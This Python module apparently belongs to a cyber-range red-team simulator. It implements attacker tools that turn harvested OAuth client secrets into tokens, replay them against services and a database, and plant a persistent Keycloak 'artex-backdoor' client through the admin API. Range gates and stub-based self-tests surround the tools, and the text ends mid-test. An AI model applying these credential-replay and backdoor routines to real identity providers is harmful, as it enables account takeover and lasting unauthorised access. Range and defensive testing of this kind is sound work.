"""Identity-plane red tools (M5.3): oauth_auth + graph_call.

The identity-plane analogues of the network-plane cred_pivot (oauth_auth) and loot (graph_call), over
the minimal IdP (swarm.topo.identity). Red harvests a client-id/secret from a compromised host, presents
them to the IdP's /token endpoint via `oauth_auth` to earn a bearer token, then uses the token via
`graph_call` to reach the resource its scope authorizes. The FLOOR (gate.oauth_check, M5.4) mediates:
an oauth_auth/graph_call whose requested scope exceeds the presented client's authorizations is
`gate.block`'d exactly as an out-of-scope host — so the only way to reach the crown scope
(warehouse.read -> db-core) is to harvest the ONE client authorized for it (analytics-etl).

Map-blind: the tools read only what red has harvested (the client's own secret + the scopes that secret
unlocks), never the full policy or the crown's location.
"""
import json
import sys
from pathlib import Path
from urllib.parse import urlencode

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from swarm.topo import identity as _id   # noqa: E402


def make_identity_tools(log, gate, *, idp=None, held_secrets=None, token_url=None, http=None,
                        crown_reader=None):
    """Return {oauth_auth, graph_call} bound to the identity-plane IR. `held_secrets` maps
    client_id -> secret for the clients red has HARVESTED (defaults to reading them from the plane for a
    pre-seeded credential-entry run; on the live path they come from red's harvested .env files).

    B2 — when `token_url` and `http` are given, oauth_auth earns a REAL Keycloak JWT: the token is
    minted by a real client-credentials grant against idp-01 (`issue_token_live`, the POST performed by
    `http(url, data)` in-range), not the in-process stub. The FLOOR still mediates first (gate.oauth_check
    on the client's authorized scopes), so an over-scoped request is `gate.block`'d before any grant."""
    plane = idp or _id.IDENTITY_PLANE
    clients = plane["clients"]
    scope_resources = plane["scope_resources"]
    secrets = dict(held_secrets or {})

    def _issue(client_id, secret, scope):
        """The token-issuing EFFECT the gate runs once it ALLOWS the scope (A15 allow-then-issue): a real
        Keycloak grant when wired to idp-01, else the in-process stub (offline tests / no live IdP)."""
        if token_url and http is not None:
            return _id.issue_token_live(client_id, secret, scope, token_url=token_url, http=http)
        return _id.issue_token(client_id, secret, scope)

    def _held_scopes():
        from swarm.asset_belief import AssetBelief
        return {t["scope"] for t in AssetBelief.from_log(log.entries()).identity["tokens"]}

    def t_oauth_auth(**kw):
        client_id = kw.get("target") or ""
        scope = kw.get("scope") or ""
        secret = kw.get("secret") or secrets.get(client_id)
        authorized = set(clients.get(client_id, {}).get("scopes", []))
        # the FLOOR mediates the requested scope FIRST (gate.block if it exceeds the client's authz).
        # remediation A15: the gate runs the /token presentation as the mediated EFFECT — allow-then-issue
        # on an authorized scope; on the floor-off arm the IdP decides first and floor_off_exec is recorded
        # only if a token was actually issued.
        allowed, token = gate.oauth_check("red", client_id, scope,
                                          lambda: _issue(client_id, secret, scope),
                                          authorized_scopes=authorized, resource=scope_resources.get(scope))
        if not allowed and token is None and not getattr(gate, "floor_off", False):
            return {"authorized": False, "blocked": True, "client_id": client_id, "scope": scope}
        if not token:
            log.append("red", "oauth_failed", {"client_id": client_id, "scope": scope,
                                               "reason": "bad secret or unauthorized scope"})
            return {"authorized": False, "client_id": client_id, "scope": scope}
        log.append("red", "state.mutate", {"state": "oauth_token", "client_id": client_id,
                                           "scope": scope, "token": token[:20]})
        return {"authorized": True, "client_id": client_id, "scope": scope, "token": token}

    def t_graph_call(**kw):
        resource = kw.get("target") or ""
        scope = kw.get("scope") or ""
        held = _held_scopes()
        # red must HOLD a token for `scope` AND that scope must authorize the target resource.
        authorized_here = {s for s in held if scope_resources.get(s) == resource}
        allowed, reached = gate.oauth_check("red", "graph_call", scope, lambda: scope in held,
                                            authorized_scopes=authorized_here, resource=resource)
        if not allowed or not reached:
            return {"reached": False, "blocked": True, "resource": resource, "scope": scope}
        if scope == plane.get("crown_scope") or resource == scope_resources.get(plane.get("crown_scope")):
            # reaching the crown tier via the identity plane: an exfil effect (recorded, floor-relevant).
            # B4 route B — if a live crown DATA service is wired (`crown_reader`), the warehouse.read token
            # authorizes a REAL crown read: the identity route genuinely reaches the data (the floor/scope
            # authorizes; Postgres serves). `crown_reader(resource) -> pii_text` runs the real query; the
            # read grounds on PII content. Absent a live DB, it stays the recorded identity-plane exfil.
            loot = None
            if crown_reader is not None:
                try:
                    loot = crown_reader(resource)
                except Exception:                                    # noqa: BLE001
                    loot = None
            if loot:
                log.append("red", "crown.access", {"host": resource, "via": "graph_call:oauth",
                           "scope": scope, "bytes": len(loot), "dataset": "customer_pii_records"})
                log.append("red", "state.mutate", {"state": "exfil", "dst": resource, "via": "graph_call",
                                                   "scope": scope, "loot_path": f"oauth://{scope}",
                                                   "grounded": True})
                return {"reached": True, "crown": True, "resource": resource, "grounded": True}
            log.append("red", "state.mutate", {"state": "exfil", "dst": resource, "via": "graph_call",
                                               "scope": scope, "loot_path": f"oauth://{scope}"})
            return {"reached": True, "crown": True, "resource": resource}
        log.append("range", "discovery", {"kind": "services", "host": resource, "scanned_ip": resource,
                                          "services": {}, "via": "graph_call"})
        return {"reached": True, "resource": resource}

    return {"oauth_auth": t_oauth_auth, "graph_call": t_graph_call}


def seed_credential_entry(log, client_id, idp=None):
    """M5.5 credential-entry mode: red BEGINS the episode knowing ONE non-privileged client-id/secret +
    the IdP URL (as if it already holds a leaked low-privilege credential). The secret itself is held
    out-of-band (held_secrets), never on red's map-blind channel. Returns the seeded client's scopes.

    remediation 2026-11-10 (audit M3): seeds the FULL identity discovery — the application, its SERVICE
    PRINCIPAL, and its TRUST EDGES (scope -> resource) — so the frontier actually OFFERS oauth_auth (per
    discovered service principal) and, once a token is held, graph_call. Previously only the application
    was seeded, so neither identity move was ever reachable on the credential-entry arm. A trust edge's
    `resource` is a network-plane host NAME: on red's rendered surface it is rewritten to its IP by the
    map-blind rail (H2/P1.2), exactly like any gate-resolved host. (The live identity plane / idp-01 is
    owner-verified; see the map-blindness note in docs for the client-id naming on the live range.)"""
    plane = idp or _id.IDENTITY_PLANE
    c = plane["clients"].get(client_id, {})
    token_url = f"http://{plane['idp_host']}:{plane['port']}/token"
    scope_resources = plane.get("scope_resources", {})
    evs = [{"kind": "application", "client_id": client_id, "token_url": token_url, "home": c.get("home")},
           {"kind": "service_principal", "sp": c.get("sp") or f"sp-{client_id}", "client_id": client_id}]
    for sc in c.get("scopes", []):
        evs.append({"kind": "trust_edge", "client_id": client_id, "scope": sc,
                    "resource": scope_resources.get(sc)})
    for ev in evs:
        log.append("range", "discovery", {**ev, "fidelity": "real",
                   "note": "credential-entry seed: the one low-priv OAuth client red is given (IdP URL only)"})
    return set(c.get("scopes", []))


# ─────────────────────── RB1: the service layout (incident) — the SERVICE decides ───────────────────
# On the incident layout the three internal services (mail/wiki/tickets) and the login service check
# tokens THEMSELVES (range/service.py). Red moves onward by PRESENTING a HARVESTED identity: it sends a
# REAL request through its earned channel on the foothold — a client-credentials grant to the login
# service for a token, then that token (Bearer) to the service it is targeting — and the SERVICE decides
# (an accept, or the identical bare 403 "no\n" answered after the refusal delay). The engine records the
# service's answer; it does NOT rule on the identity question. This is the break from the six-zone plane,
# where `gate.oauth_check` (make_identity_tools above) was the authority. Here the gate mediates LEVEL 0
# only — is the service IP in the range at all (gate.dispatch) — and the service owns levels 2, 3 and 4.
#
# MAP-BLIND by construction: red's rendered surface names the service by the IP it DISCOVERED and the
# identity by an OPAQUE handle. The real client-id / secret / scope strings stay in red's private,
# out-of-band inventory (`held_identities`) and go only on the wire — never onto red's menu. (They embed
# machine names — portal-app, tickets, tickets.read — which the map-blind rail would otherwise abort on;
# `_tok_regex` matches `portal` inside `portal-app`.) Red learns what an identity unlocks by TRYING it and
# reading the bare no, never from ground truth: it tries the identity's own configured scopes (harvested
# from the app's config on the owned box) against a discovered service IP until one is accepted.

def make_service_identity_tools(log, gate, *, http_fn, held_identities, foothold_container=None,
                                service_port=None, on_plant=None):
    """Return {"present_identity": tool} for the incident layout.

    `http_fn(url, method, headers, body) -> (status:int, body:str)` is red's earned channel FROM THE
    FOOTHOLD (the real one curls with the foothold's own client certificate so the service's mutual-proof
    and from-where checks see the machine the identity belongs to; a scripted stub in tests). It performs
    exactly the request red asks for and returns what the service answered — the engine never decides.

    `held_identities` is red's private, out-of-band inventory of what it HARVESTED: either a dict or a
    zero-arg callable returning one, shaped {handle: {client_id, secret, token_url, scopes:[...]}}. The
    values are the real strings red found on the owned box; they are never logged and never rendered.

    `foothold_container` / `service_port` are passed to gate.dispatch for the level-0 reach record
    (which container the request leaves from, which port the service listens on). `service_port` defaults
    to the incident service port."""
    port = int(service_port or _id.SERVICE_PORT)

    def _inventory():
        inv = held_identities() if callable(held_identities) else held_identities
        return dict(inv or {})

    def _resolve(handle):
        inv = _inventory()
        if handle and handle in inv:
            return inv[handle]
        if handle is None and len(inv) == 1:          # one held identity: no handle needed
            return next(iter(inv.values()))
        return None

    def _grant(bundle, scope):
        """A real client-credentials grant to the login service. Returns (status, jwt|None)."""
        form = {"grant_type": "client_credentials", "client_id": bundle.get("client_id", ""),
                "client_secret": bundle.get("secret", "")}
        if scope:
            form["scope"] = scope
        status, body = http_fn(bundle.get("token_url", ""), "POST",
                               {"Content-Type": "application/x-www-form-urlencoded"}, urlencode(form))
        jwt = None
        if 200 <= int(status or 0) < 300:
            try:
                jwt = (json.loads(body) or {}).get("access_token")
            except (ValueError, TypeError):
                jwt = None
        return int(status or 0), jwt

    def _read(service_ip, jwt, scheme="https"):
        """Present the token (Bearer) to the service's /records. Returns (status, record_count).
        The scheme follows the identity plane's mutual_proof setting (https with mTLS on, http off),
        read from the harvested token URL — a hardcoded https read fails to connect to an http service
        (read_status 0), which is not the service refusing."""
        url = f"{scheme}://{service_ip}:{port}/records"
        status, body = http_fn(url, "GET", {"Authorization": "Bearer " + jwt}, "")
        n = 0
        if 200 <= int(status or 0) < 300:
            try:
                n = len((json.loads(body) or {}).get("ids", []))
            except (ValueError, TypeError):
                n = 0
        return int(status or 0), n

    def _present(service_ip, bundle):
        """Try the identity's held scopes against the service until one is accepted; red reads the bare
        no otherwise. Returns the observed outcome (the SERVICE's answer, not an engine decision)."""
        scopes = list(bundle.get("scopes") or [None])
        scheme = "http" if str(bundle.get("token_url") or "").startswith("http://") else "https"
        token_status = read_status = 0
        for idx, scope in enumerate(scopes):
            st, jwt = _grant(bundle, scope)
            token_status = st
            if not jwt:
                continue
            rst, nrec = _read(service_ip, jwt, scheme)
            read_status = rst
            if 200 <= rst < 300:
                return {"accepted": True, "token_status": st, "read_status": rst,
                        "records_read": nrec, "scope_index": idx}
        return {"accepted": False, "token_status": token_status, "read_status": read_status,
                "records_read": 0, "scope_index": None}

    def t_present_identity(**kw):
        service_ip = kw.get("target") or ""
        handle = kw.get("handle") or kw.get("identity_handle")
        bundle = _resolve(handle)
        if not bundle:
            log.append("red", "identity.present",
                       {"service": service_ip, "handle": handle, "outcome": "no-identity",
                        "note": "no harvested identity held for this handle"})
            return {"presented": False, "reason": "no held identity", "service": service_ip}

        def _effect():
            return _present(service_ip, bundle)
        # LEVEL 0 only: the gate records the in-range reach to the service IP (map-blind) and runs the
        # presentation; the SERVICE decides the identity/permission question inside the effect.
        try:
            from swarm.gate import OutOfScope
            answer = gate.dispatch("red", "present_identity", service_ip, _effect, verb="read",
                                   container=foothold_container, port=port, proto="tcp")
        except Exception as e:                                # OutOfScope (service not in range) etc.
            if type(e).__name__ == "OutOfScope":
                return {"presented": False, "blocked": True, "service": service_ip}
            raise
        log.append("red", "identity.present",
                   {"service": service_ip, "handle": handle,
                    "outcome": "accepted" if answer["accepted"] else "refused",
                    "token_status": answer["token_status"], "read_status": answer["read_status"],
                    "records_read": answer["records_read"],
                    "note": "presented a harvested identity to a token-checking service; the SERVICE "
                            "decided (an accept, or the identical bare no) — the engine only mediated "
                            "the level-0 reach"})
        if answer["accepted"]:
            # red now holds read access to this service's records via this identity (belief, map-blind).
            # State advances only on an observed effect (the spine law): the confirmation is the
            # service's own reply to the read (its status and the records it carried), observed by the
            # channel, not the attacker's word.
            from swarm import spine as _spine
            c = _spine.confirm(log, "identity_access", service_ip, observed_by="service-response",
                               simulated=False, method="the service's reply to the read",
                               read_status=answer["read_status"], records_read=answer["records_read"])
            _spine.mutate(log, "red", "identity_access", service_ip, via_confirm=c["seq"],
                          service=service_ip, handle=handle, records_read=answer["records_read"])
        return {"presented": True, "accepted": answer["accepted"], "service": service_ip, **answer}

    def _login_host(token_url):
        from urllib.parse import urlsplit
        u = urlsplit(token_url or "")
        return u.hostname or "", (u.port or (443 if u.scheme == "https" else 80))

    def _admin_url(token_url):
        # the Keycloak admin REST endpoint for creating a client, derived from the realm token URL:
        # .../realms/<realm>/protocol/openid-connect/token -> .../admin/realms/<realm>/clients
        base = (token_url or "").rsplit("/protocol/", 1)[0]       # https://<ip>:<port>/realms/<realm>
        return base.replace("/realms/", "/admin/realms/", 1).rstrip("/") + "/clients"

    def t_persist_identity(**kw):
        """RB5 — identity-plane persistence: red asks the login service to create a lasting identity (the
        OAuth-backdoor equal). The SERVICE decides (identity rule 5: only the admin may create identities /
        raise permissions; with rule 5 off an ordinary identity may too). Map-blind (opaque handle)."""
        handle = kw.get("handle") or kw.get("identity_handle") or kw.get("target")
        bundle = _resolve(handle)
        if not bundle:
            log.append("red", "red.persist_identity", {"handle": handle, "outcome": "no-identity",
                       "note": "no harvested identity held to request a backdoor identity with"})
            return {"planted": False, "reason": "no held identity"}
        login_ip, login_port = _login_host(bundle.get("token_url"))
        _ts, jwt = _grant(bundle, None)                          # a token to present at the admin endpoint
        # the backdoor red plants, with a secret RED chooses (so red can authenticate as it on return,
        # after the defender cancels or disables red's original identity). Derived, not a range secret.
        import hashlib as _hl
        bd_secret = _hl.sha256(((handle or "") + "|artex-backdoor").encode()).hexdigest()[:32]
        bd_handle = "svcid-bd-" + _hl.sha256(bd_secret.encode()).hexdigest()[:8]

        def _effect():
            if not jwt:
                return {"planted": False, "token_status": _ts, "admin_status": 0}
            body = json.dumps({"clientId": "artex-backdoor", "secret": bd_secret, "enabled": True,
                               "serviceAccountsEnabled": True, "publicClient": False})
            st, _b = http_fn(_admin_url(bundle["token_url"]), "POST",
                             {"Authorization": "Bearer " + jwt, "Content-Type": "application/json"}, body)
            return {"planted": 200 <= int(st or 0) < 300, "token_status": _ts, "admin_status": int(st or 0)}
        try:
            answer = gate.dispatch("red", "persist_identity", login_ip, _effect, verb="mutate",
                                   container=foothold_container, port=login_port, proto="tcp")
        except Exception as e:                                   # OutOfScope (login not in range) etc.
            if type(e).__name__ == "OutOfScope":
                return {"planted": False, "blocked": True}
            raise
        log.append("red", "red.persist_identity",
                   {"login": login_ip, "handle": handle,
                    "outcome": "planted" if answer["planted"] else "refused",
                    "admin_status": answer.get("admin_status"),
                    "note": "asked the login service to create a lasting identity (the OAuth-backdoor "
                            "equal); the SERVICE decided — identity rule 5 governs (only the admin may; "
                            "with rule 5 off an ordinary identity may too). This is HOW red returns on "
                            "the identity plane after a defender removal."})
        if answer["planted"]:
            # red now HOLDS the backdoor (its own secret) — fold it into red's private inventory and record
            # a map-blind service_identity discovery, so after the defender cancels/disables red's original
            # identity, red can PRESENT the backdoor and come back. The return measure reads this.
            backdoor = {"handle": bd_handle, "client_id": "artex-backdoor", "secret": bd_secret,
                        "token_url": bundle.get("token_url"), "scopes": []}
            if on_plant is not None:
                on_plant(backdoor)
            log.append("red", "discovery",
                       {"fidelity": "real", "source": "identity-persistence", "kind": "service_identity",
                        "handle": bd_handle, "home": login_ip,
                        "note": "a lasting identity red PLANTED (OAuth backdoor); held in red's private "
                                "inventory for return after a defender removal (map-blind)."})
        return {"planted": answer["planted"], "login": login_ip, "backdoor_handle": bd_handle, **answer}

    return {"present_identity": t_present_identity, "persist_identity": t_persist_identity}


def make_db_forge_tool(log, gate, *, db_fn, held_db_identities, foothold_container=None, db_port=None):
    """RB4 — the forged-session / database path. Red reaches the database over the one allowed app->db
    connection with a HARVESTED DB identity, forges a session row and reads the protected records
    (level-4 harm). The DATABASE decides (identity rule 4, mutual proof, governs the connection); the gate
    mediates level 0 only (is the DB IP in range).

    `db_fn(db_ip, bundle) -> {connected, forged, records_read}` is red's real DB channel from the foothold
    (psql with the harvested cred + the foothold's own client cert; a scripted stub in tests). `bundle` is
    the private harvested identity {db_user, db_password, db_name, ...} — never logged. `held_db_identities`
    is red's private inventory {handle: bundle}, a dict or a zero-arg callable."""
    def _inv():
        inv = held_db_identities() if callable(held_db_identities) else held_db_identities
        return dict(inv or {})

    def _resolve(handle):
        inv = _inv()
        if handle and handle in inv:
            return inv[handle]
        if handle is None and len(inv) == 1:
            return next(iter(inv.values()))
        return None

    def t_forge_session(**kw):
        db_ip = kw.get("target") or ""
        handle = kw.get("handle") or kw.get("identity_handle")
        bundle = _resolve(handle)
        if not bundle:
            log.append("red", "identity.forge", {"db": db_ip, "handle": handle, "outcome": "no-identity",
                       "note": "no harvested DB identity held for this handle"})
            return {"forged": False, "reason": "no held DB identity", "db": db_ip}

        def _effect():
            return db_fn(db_ip, bundle) or {}
        try:
            answer = gate.dispatch("red", "forge_session", db_ip, _effect, verb=None,
                                   container=foothold_container, port=int(db_port or 5432), proto="tcp")
        except Exception as e:                                # OutOfScope (DB not in range) etc.
            if type(e).__name__ == "OutOfScope":
                return {"forged": False, "blocked": True, "db": db_ip}
            raise
        connected = bool(answer.get("connected"))
        records = int(answer.get("records_read") or 0)
        log.append("red", "identity.forge",
                   {"db": db_ip, "handle": handle,
                    "outcome": "accepted" if connected else "refused",
                    "forged": bool(answer.get("forged")), "records_read": records,
                    "note": "reached the database over the allowed app->db connection with a harvested "
                            "identity; the DATABASE decided (rule 4 governs) — the engine mediated the "
                            "level-0 reach only. A read of protected records is level-4 harm."})
        if connected and records:
            from swarm import spine as _spine           # the spine law: confirm (the database's reply), then mutate
            c = _spine.confirm(log, "forge_session", db_ip, observed_by="database-response",
                               simulated=False, method="the database's reply to the read",
                               records_read=records)
            _spine.mutate(log, "red", "forge_session", db_ip, via_confirm=c["seq"],
                          db=db_ip, handle=handle, records_read=records)
        return {"forged": bool(answer.get("forged")), "connected": connected, "records_read": records,
                "db": db_ip}

    return {"forge_session": t_forge_session}


def _selfcheck():
    import tempfile
    from swarm.eventlog import EventLog
    from swarm.gate import Gate
    d = Path(tempfile.mkdtemp())

    def _tools(log):
        gate = Gate([], log)
        return make_identity_tools(log, gate, held_secrets={
            "backup-sync": "bk_s3cr3t_2026", "analytics-etl": "an_s3cr3t_2026"})

    # 1) a client reaching its AUTHORIZED scope earns a token (state.mutate oauth_token).
    log = EventLog(d / "a.jsonl")
    tools = _tools(log)
    r = tools["oauth_auth"](target="analytics-etl", scope="warehouse.read", verb="oauth_auth")
    assert r["authorized"] and r.get("token"), r
    assert any(e["action"] == "state.mutate" and (e["data"] or {}).get("state") == "oauth_token"
               for e in log.entries())
    # then graph_call to the crown resource with the held token -> an exfil effect.
    g = tools["graph_call"](target="db-core", scope="warehouse.read", verb="graph_call")
    assert g["reached"] and g.get("crown"), g
    assert any(e["action"] == "state.mutate" and (e["data"] or {}).get("state") == "exfil"
               for e in log.entries())

    # 1b) B4 route B: with a live crown DATA service (`crown_reader`), the warehouse.read token
    #     authorizes a REAL crown read — graph_call returns grounded + records a crown.access. A reader
    #     that returns nothing (no real PII) leaves the reach ungrounded (never a fake success).
    log1b = EventLog(d / "a4.jsonl")
    t1b = make_identity_tools(log1b, Gate([], log1b),
                              held_secrets={"analytics-etl": "an_s3cr3t_2026"},
                              crown_reader=lambda res: "name,account_ref BW-90011222 Power of attorney on file")
    assert t1b["oauth_auth"](target="analytics-etl", scope="warehouse.read")["authorized"]
    gb = t1b["graph_call"](target="db-core", scope="warehouse.read")
    assert gb.get("grounded") and gb.get("crown"), ("route B must ground on a real crown read", gb)
    assert any(e["action"] == "crown.access" and (e["data"] or {}).get("via") == "graph_call:oauth"
               for e in log1b.entries()), "route B must record a grounded crown.access"

    # 2) THE FLOOR: backup-sync requesting the crown scope is BLOCKED (gate.block), no token.
    log2 = EventLog(d / "b.jsonl")
    t2 = _tools(log2)
    rb = t2["oauth_auth"](target="backup-sync", scope="warehouse.read", verb="oauth_auth")
    assert rb["blocked"] and not rb["authorized"], rb
    assert any(e["action"] == "gate.block" and (e["data"] or {}).get("plane") == "identity"
               for e in log2.entries()), "an unauthorized scope is a gate.block on the identity plane"

    # 3) graph_call WITHOUT a held token is blocked (no silent reach).
    log3 = EventLog(d / "c.jsonl")
    t3 = _tools(log3)
    rg = t3["graph_call"](target="db-core", scope="warehouse.read", verb="graph_call")
    assert rg["blocked"] and not rg["reached"], "graph_call with no held token must be blocked"

    # 4) M5.5 credential-entry seed: a low-priv client's application enters belief (IdP URL only), and
    #    build_agent_tools merges the identity tools so the worker can call oauth_auth/graph_call.
    from swarm.asset_belief import AssetBelief
    log4 = EventLog(d / "d.jsonl")
    scopes = seed_credential_entry(log4, "backup-sync")
    assert scopes == {"storage.read", "storage.write"} and "warehouse.read" not in scopes, scopes
    _belief4 = AssetBelief.from_log(log4.entries())
    assert "backup-sync" in _belief4.identity["apps"], "the seeded app enters belief"
    # remediation 2026-11-10 (audit M3): the seed now emits the service_principal + trust_edges too, so the
    # FRONTIER OFFERS oauth_auth on the credential-entry arm (previously only the application was seeded, so
    # the identity moves were never reachable).
    assert _belief4.identity["service_principals"], "M3: the seed emits the service principal"
    assert _belief4.identity["trust_edges"], "M3: the seed emits the trust edge(s)"
    from swarm.attack_graph_service import FrontierService
    _fmoves4 = FrontierService().frontier(_belief4)
    assert any(m["action"] == "oauth_auth" and m["target"] == "backup-sync" for m in _fmoves4), \
        ("M3: the frontier must offer oauth_auth after a credential-entry seed", [m["action"] for m in _fmoves4])
    # map-blind: a non-host-colliding test IdP (resources are IPs, client id opaque) still offers oauth_auth
    # and the rendered menu carries no ground-truth host name, so the rail passes.
    from swarm.live_agent import scan_red_surface
    from swarm.red_driver import render_frontier_menu
    _plane = {"idp_host": "idp-test", "port": 8081,
              "clients": {"vendor-feed-a7f3": {"secret": "x", "scopes": ["feed.read"],
                                               "home": "10.9.0.5", "sp": "sp-vendor-feed-a7f3"}},
              "scope_resources": {"feed.read": "10.60.0.20"}}
    log5 = EventLog(d / "e.jsonl")
    seed_credential_entry(log5, "vendor-feed-a7f3", idp=_plane)
    _menu5 = render_frontier_menu(FrontierService().frontier(AssetBelief.from_log(log5.entries())))
    assert "oauth_auth" in _menu5, ("M3: the map-blind test IdP still offers oauth_auth", _menu5)
    scan_red_surface(_menu5, ground_truth={"host_tier": {"web01": "T2", "db-core": "T1"},
                                           "crown_loot": {"host": "db-core", "user": "dbadmin"}},
                     start_subnet="10.9.0.0/24", surface="menu")   # raises on a GT-name leak
    from swarm.red_tools import build_agent_tools

    class _G2:
        def allows(self, *a, **k):
            return True
    idt = _tools(log4)
    tset, _ = build_agent_tools(log4, _G2(), attacker_container="range-attacker",
                                foothold_container="range-web01", entry_net="10.90.0.0/24",
                                identity_tools=idt)
    assert "oauth_auth" in tset and "graph_call" in tset, "build_agent_tools merges the identity tools"

    # ── RB1: the service layout (incident) — the SERVICE decides, not the gate ──
    import urllib.parse as _up
    SVC_TICKETS, SVC_MAIL = "10.130.0.21", "10.130.0.22"
    held = {"h1": {"client_id": "portal-app", "secret": "sek_32char_xxxxxxxxxxxxxxxxxx",
                   "token_url": "https://10.70.0.9:8081/token", "scopes": ["tickets.read", "tickets.write"]}}
    calls = []

    def _svc_stub(url, method, headers, body):
        """A scripted stand-in for the real earned-channel curl: the login issues a token for a scope the
        identity holds; the records service accepts a token whose scope names IT, else the identical bare
        no. (A stub of the SERVICE's decision — the tool under test never decides.)"""
        calls.append((url, method))
        if url.endswith("/token"):                              # the login /token client-credentials grant
            form = dict(p.split("=", 1) for p in body.split("&") if "=" in p)
            scope = _up.unquote(form.get("scope", ""))
            if form.get("client_id") == "portal-app" and form.get("client_secret", "").startswith("sek_"):
                return 200, json.dumps({"access_token": "jwt." + (scope or "noscope")})  # aud rides on scope
            return 403, "no\n"
        if url.endswith("/records"):                        # the records service (checks the token's aud)
            auth = headers.get("Authorization", "")
            want = "tickets" if SVC_TICKETS in url else ("mail" if SVC_MAIL in url else "?")
            if auth.startswith("Bearer jwt.") and want in auth:
                return 200, json.dumps({"service": want, "synthetic": True, "ids": [1, 2, 3]})
            return 403, "no\n"
        if url.endswith("/clients"):                        # the admin create-identity endpoint (rule 5)
            # rule 5 OFF here: an ordinary identity holding a token may create a backdoor identity.
            auth = headers.get("Authorization", "")
            return (201, json.dumps({"id": "backdoor"})) if auth.startswith("Bearer jwt.") else (403, "no\n")
        return 404, ""

    log_rb = EventLog(d / "rb1.jsonl")
    gate_rb = Gate([SVC_TICKETS, SVC_MAIL, "10.70.0.9"], log_rb)   # services + login in range (level 0)
    trb = make_service_identity_tools(log_rb, gate_rb, http_fn=_svc_stub, held_identities=held,
                                      foothold_container="range-portal", service_port=8443)
    # 1) present the harvested identity to the tickets service IP: accepted, records read; the SERVICE
    #    decided; the engine only mediated the level-0 reach.
    r = trb["present_identity"](target=SVC_TICKETS, handle="h1", verb="present_identity")
    assert r["presented"] and r["accepted"] and r["records_read"] == 3, r
    _evs = log_rb.entries()
    assert any(e["action"] == "gate.allow" and (e["data"] or {}).get("target") == SVC_TICKETS
               for e in _evs), "the level-0 reach to the service IP is mediated (gate.allow)"
    assert not any(e["action"] in ("gate.oauth_check", "gate.block") for e in _evs), \
        "the engine must NOT rule the identity question on the service layout"
    _ip = [e for e in _evs if e["action"] == "identity.present"][-1]
    assert _ip["data"]["outcome"] == "accepted" and _ip["data"]["records_read"] == 3, _ip
    # a REAL request was made to the login /token AND the service /records (the service answered).
    assert any(u.endswith("/token") for u, _m in calls) and any(u.endswith("/records") for u, _m in calls), calls
    # MAP-BLIND: the real client-id / secret / scope strings never reach the log.
    _blob = json.dumps(_evs)
    for _gt in ("portal-app", "sek_", "tickets.read", "tickets.write"):
        assert _gt not in _blob, f"map-blind: ground-truth identity string {_gt!r} leaked into the log"
    # 2) present the SAME identity to the mail service IP: the service refuses (wrong service) — a bare no.
    r2 = trb["present_identity"](target=SVC_MAIL, handle="h1", verb="present_identity")
    assert r2["presented"] and not r2["accepted"], r2
    assert [e for e in log_rb.entries() if e["action"] == "identity.present"][-1]["data"]["outcome"] \
        == "refused", "a token that worked at one service is refused at another (the service decides)"
    # 3) a service OUT of range is a level-0 block (the gate rules level 0); no present is attempted.
    log_rb2 = EventLog(d / "rb1b.jsonl")
    gate_rb2 = Gate([SVC_TICKETS], log_rb2)                 # SVC_MAIL is NOT in range here
    trb2 = make_service_identity_tools(log_rb2, gate_rb2, http_fn=_svc_stub, held_identities=held)
    r3 = trb2["present_identity"](target=SVC_MAIL, handle="h1")
    assert not r3["presented"] and r3.get("blocked"), ("a service out of range is a level-0 gate block", r3)

    # ── RB4: the forged-session / database path — the DATABASE decides (identity rule 4) ──
    DB_IP = "10.120.0.9"
    held_db = {"d1": {"db_user": "warehouse_reader", "db_password": "pw_24char_aaaaaaaaaaaaaa",
                      "db_name": "crown", "db_ip": DB_IP}}
    db_calls = []

    def _db_allow(db_ip, bundle):                           # rule 4 OFF: the forge + read succeed
        db_calls.append(db_ip)
        return {"connected": True, "forged": True, "records_read": 5}

    def _db_refuse(db_ip, bundle):                          # rule 4 ON: the connection is refused (no cert)
        db_calls.append(db_ip)
        return {"connected": False, "forged": False, "records_read": 0}

    log_f = EventLog(d / "rb4.jsonl")
    tf = make_db_forge_tool(log_f, Gate([DB_IP], log_f), db_fn=_db_allow, held_db_identities=held_db,
                            foothold_container="range-portal", db_port=5432)
    rf = tf["forge_session"](target=DB_IP, handle="d1", verb="forge_session")
    assert rf["forged"] and rf["connected"] and rf["records_read"] == 5, rf
    _fevs = log_f.entries()
    assert any(e["action"] == "gate.allow" and (e["data"] or {}).get("target") == DB_IP for e in _fevs), \
        "the level-0 reach to the DB IP is mediated (gate.allow)"
    assert not any(e["action"] == "gate.block" for e in _fevs), \
        "the gate does NOT rule the DB identity/data question (the database does)"
    _fe = [e for e in _fevs if e["action"] == "identity.forge"][-1]
    assert _fe["data"]["outcome"] == "accepted" and _fe["data"]["records_read"] == 5, _fe
    for _gt in ("warehouse_reader", "pw_24char"):
        assert _gt not in json.dumps(_fevs), f"map-blind: DB credential {_gt!r} leaked into the log"
    # rule 4 ON: the DB refuses the connection — a recorded refusal, no harm.
    log_f2 = EventLog(d / "rb4b.jsonl")
    tf2 = make_db_forge_tool(log_f2, Gate([DB_IP], log_f2), db_fn=_db_refuse, held_db_identities=held_db)
    rf2 = tf2["forge_session"](target=DB_IP, handle="d1")
    assert not rf2["connected"] and rf2["records_read"] == 0, rf2
    assert [e for e in log_f2.entries() if e["action"] == "identity.forge"][-1]["data"]["outcome"] \
        == "refused", "rule 4 on: the DB refuses (a recorded bare no, no harm)"

    # ── RB5: identity-plane persistence — the SERVICE decides (identity rule 5) ──
    #   rule 5 OFF (the stub accepts the admin create): red plants a lasting identity.
    rp = trb["persist_identity"](target="h1", handle="h1", verb="persist_identity")
    assert rp["planted"], ("rule 5 off: an ordinary identity may create a backdoor identity", rp)
    _pe = [e for e in log_rb.entries() if e["action"] == "red.persist_identity"][-1]
    assert _pe["data"]["outcome"] == "planted" and _pe["data"]["admin_status"] == 201, _pe
    assert "portal-app" not in json.dumps(log_rb.entries()), "map-blind: no identity value in the log"

    #   rule 5 ON: a stub whose admin endpoint refuses an ordinary identity -> the service refuses.
    def _svc_stub_rule5(url, method, headers, body):
        if url.endswith("/token"):
            return 200, json.dumps({"access_token": "jwt.noscope"})
        if url.endswith("/clients"):
            return 403, "no\n"                              # rule 5 ON: only the admin may create
        return 404, ""
    log_p5 = EventLog(d / "rb5.jsonl")
    tp5 = make_service_identity_tools(log_p5, Gate(["10.70.0.9"], log_p5), http_fn=_svc_stub_rule5,
                                      held_identities={"h1": {"client_id": "portal-app", "secret": "sek_x",
